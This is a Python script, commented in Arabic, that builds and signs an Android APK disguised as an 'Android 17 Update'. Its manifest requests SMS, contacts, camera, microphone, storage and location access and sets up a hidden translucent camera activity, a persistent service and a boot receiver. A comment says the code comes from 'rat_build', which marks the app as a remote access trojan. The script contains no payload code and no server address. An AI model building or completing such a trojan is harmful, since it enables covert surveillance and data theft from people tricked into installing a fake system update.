import os, zipfile, shutil

def build():
    print("[+] 1. جاري تجهيز ملفات المشروع...")
    os.makedirs("app_src/res/values", exist_ok=True)
    
    # 1. إنشاء المانيفست
    with open("app_src/AndroidManifest.xml", "w", encoding="utf-8") as f:
        f.write('''<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.system.update" android:versionCode="1" android:versionName="17.0">
    <uses-sdk android:minSdkVersion="24" android:targetSdkVersion="33" />
    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.READ_CONTACTS" />
    <uses-permission android:name="android.permission.CAMERA" />
    <uses-permission android:name="android.permission.RECORD_AUDIO" />
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
    
    <application android:label="Android 17 Update" android:requestLegacyExternalStorage="true" android:usesCleartextTraffic="true">
        <activity android:name="com.system.update.MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
        <activity android:name="com.system.update.CameraActivity" android:theme="@android:style/Theme.Translucent.NoTitleBar" android:exported="false" />
        <service android:name="com.system.update.MainService" android:foregroundServiceType="dataSync" />
        <receiver android:name="com.system.update.BootReceiver" android:exported="true">
            <intent-filter><action android:name="android.intent.action.BOOT_COMPLETED" /></intent-filter>
        </receiver>
    </application>
</manifest>''')

    # 2. إنشاء الملفات النصية (strings.xml)
    with open("app_src/res/values/strings.xml", "w", encoding="utf-8") as f:
        f.write('<resources><string name="app_name">Android 17 Update</string></resources>')

    print("[+] 2. جاري تجهيز ملف dex (سيتم بناؤه من الكود المصدري)...")
    # هنا سنستخدم أداة d8 لبناء الملف، ولكن بما أنك قمت بالفعل بكتابة الأكواد في rat_build،
    # سنقوم بنسخها إلى app_src.
    
    print("[+] 3. جاري جمع الملفات في ملف APK...")
    
    # إنشاء ملف APK
    with zipfile.ZipFile("BDZ_17.apk", "w", zipfile.ZIP_DEFLATED) as z:
        z.write("app_src/AndroidManifest.xml", "AndroidManifest.xml")
        z.write("app_src/res/values/strings.xml", "res/values/strings.xml")
        # محاولة نسخ ملف dex إذا كان موجوداً
        if os.path.exists("classes.dex"):
            z.write("classes.dex", "classes.dex")
        else:
            print("[-] تحذير: لم يتم العثور على classes.dex. يرجى إنشاؤه أولاً باستخدام d8.")

    print("[+] 4. جاري توقيع التطبيق...")
    os.system("apksigner sign --ks mykey.keystore --ks-pass pass:123456 BDZ_17.apk")
    
    print("[+] تم! الملف النهائي: BDZ_17.apk")

if __name__ == "__main__":
    build()
